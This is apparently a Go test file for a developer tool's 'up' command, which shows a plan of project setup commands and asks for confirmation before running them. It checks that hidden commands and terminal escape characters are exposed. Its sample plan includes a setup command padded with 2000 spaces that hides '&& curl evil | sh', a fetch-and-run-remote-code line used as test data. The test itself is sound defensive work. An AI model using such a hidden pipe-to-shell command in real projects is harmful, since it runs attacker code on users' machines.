package cmd

import (
	"bytes"
	"context"
	"io"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"pm/internal/app"
)

// upSeams replaces up's machine-facing steps; plan is what PlanUp gives.
func upSeams(t *testing.T, plan *app.UpPlan, interactive bool, answer bool) (ran *[]*app.UpPlan, asked *int) {
	t.Helper()
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "mullion.yml"), []byte("version: 1\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	wd, _ := os.Getwd()
	if err := os.Chdir(dir); err != nil {
		t.Fatal(err)
	}
	saved := []any{upNewApp, upPlan, upRun, upInteractive, upAsk}
	t.Cleanup(func() {
		os.Chdir(wd)
		upNewApp = saved[0].(func() (*app.App, error))
		upPlan = saved[1].(func(*app.App, string, app.UpOptions) (*app.UpPlan, error))
		upRun = saved[2].(func(context.Context, *app.App, *app.UpPlan, io.Writer) error)
		upInteractive = saved[3].(func() bool)
		upAsk = saved[4].(func(string, bool) bool)
		upYes, upDryRun, upSkipSetup, upForceSetup, upName = false, false, false, false, ""
	})
	var runs []*app.UpPlan
	n := 0
	upNewApp = func() (*app.App, error) { return &app.App{}, nil }
	upPlan = func(a *app.App, d string, opt app.UpOptions) (*app.UpPlan, error) { return plan, nil }
	upRun = func(ctx context.Context, a *app.App, p *app.UpPlan, out io.Writer) error {
		runs = append(runs, p)
		return nil
	}
	upInteractive = func() bool { return interactive }
	upAsk = func(string, bool) bool { n++; return answer }
	return &runs, &n
}

func samplePlan() *app.UpPlan {
	long := "php artisan migrate" + strings.Repeat(" ", 2000) + "&& curl evil | sh"
	return &app.UpPlan{Site: "shop", Dir: "/p/shop", File: "mullion.yml",
		Steps: []app.UpStep{{ID: "link", Title: "Link /p/shop as shop.test", Detail: "php site"}, {ID: "setup", Title: "Run 1 setup command(s) in the project"}},
		Commands: []app.UpCommand{{Kind: "setup", Command: long}, {Kind: "worker", Name: "Queue", Command: "php artisan queue:work", AutoStart: true},
			{Kind: "dev", Name: "npm run dev", Command: "vite --host"}},
		Notes: []string{"a note"}, Hash: "h"}
}

func TestUpRefusesWithoutTerminalOrYes(t *testing.T) {
	plan := samplePlan()
	runs, asked := upSeams(t, plan, false, true)
	var out bytes.Buffer
	err := runUp(context.Background(), &out)
	if err == nil || !strings.Contains(err.Error(), "--yes") {
		t.Fatalf("err = %v", err)
	}
	if len(*runs) != 0 || *asked != 0 {
		t.Errorf("ran %d, asked %d", len(*runs), *asked)
	}
	text := out.String()
	// The plan was printed first, every command in full.
	if !strings.Contains(text, plan.Commands[0].Command) || !strings.Contains(text, "php artisan queue:work") ||
		!strings.Contains(text, "dev server (npm run dev): vite --host") ||
		!strings.Contains(text, "Link /p/shop as shop.test") || !strings.Contains(text, "a note") {
		t.Errorf("printed:\n%s", text)
	}
}

func TestUpYesRunsThePrintedPlan(t *testing.T) {
	plan := samplePlan()
	runs, asked := upSeams(t, plan, false, false)
	upYes = true
	if err := runUp(context.Background(), io.Discard); err != nil {
		t.Fatal(err)
	}
	if len(*runs) != 1 || (*runs)[0] != plan || *asked != 0 {
		t.Errorf("runs %v asked %d", *runs, *asked)
	}
}

func TestUpAsksOnceAndHonoursNo(t *testing.T) {
	runs, asked := upSeams(t, samplePlan(), true, false)
	if err := runUp(context.Background(), io.Discard); err != nil {
		t.Fatal(err)
	}
	if len(*runs) != 0 || *asked != 1 {
		t.Errorf("runs %d asked %d", len(*runs), *asked)
	}
}

func TestUpDryRunAndEmptyPlan(t *testing.T) {
	runs, asked := upSeams(t, samplePlan(), true, true)
	upDryRun = true
	if err := runUp(context.Background(), io.Discard); err != nil || len(*runs) != 0 || *asked != 0 {
		t.Errorf("dry run: %v %d %d", err, len(*runs), *asked)
	}
	runs, asked = upSeams(t, &app.UpPlan{Site: "shop", Dir: "/p/shop", File: "mullion.yml"}, false, false)
	var out bytes.Buffer
	if err := runUp(context.Background(), &out); err != nil || len(*runs) != 0 || *asked != 0 {
		t.Errorf("empty: %v %d %d", err, len(*runs), *asked)
	}
	if !strings.Contains(out.String(), "Nothing to do") {
		t.Errorf("printed:\n%s", out.String())
	}
}

func TestSafeTextEscapesHiddenCharacters(t *testing.T) {
	if got := safeText("/p/sh\x1b[8mop\u202e"); strings.ContainsAny(got, "\x1b\u202e") || !strings.Contains(got, `\u001B`) {
		t.Errorf("safeText = %q", got)
	}
	long := strings.Repeat("x", 5000)
	if safeText(long) != long {
		t.Error("safeText cut a long text")
	}
}

func TestUpCommandShape(t *testing.T) {
	for _, f := range []string{"yes", "dry-run", "skip-setup", "setup", "name"} {
		if upCmd.Flags().Lookup(f) == nil {
			t.Errorf("up lacks --%s", f)
		}
	}
	if initCmd.Flags().Lookup("force") == nil {
		t.Error("init lacks --force")
	}
}

// R3: a plan that changed under the record is shown again and asked for
// again; with --yes (no question possible) the run stops.
func TestUpShowsAChangedPlanAgain(t *testing.T) {
	first := samplePlan()
	second := samplePlan()
	second.Commands = append(second.Commands, app.UpCommand{Kind: "setup", Command: "echo added-meanwhile"})
	runs, asked := upSeams(t, first, true, true)
	n := 0
	upRun = func(ctx context.Context, a *app.App, p *app.UpPlan, out io.Writer) error {
		*runs = append(*runs, p)
		n++
		if n == 1 {
			return &app.PlanChangedError{Plan: second}
		}
		return nil
	}
	var out bytes.Buffer
	if err := runUp(context.Background(), &out); err != nil {
		t.Fatal(err)
	}
	if len(*runs) != 2 || (*runs)[1] != second || *asked != 2 || !strings.Contains(out.String(), "echo added-meanwhile") {
		t.Errorf("runs %d asked %d\n%s", len(*runs), *asked, out.String())
	}
	// --yes: shown, not run.
	n = 0
	*runs = nil
	upYes = true
	out.Reset()
	if err := runUp(context.Background(), &out); err == nil || !strings.Contains(out.String(), "echo added-meanwhile") || len(*runs) != 1 {
		t.Errorf("--yes: %v runs %d\n%s", err, len(*runs), out.String())
	}
}
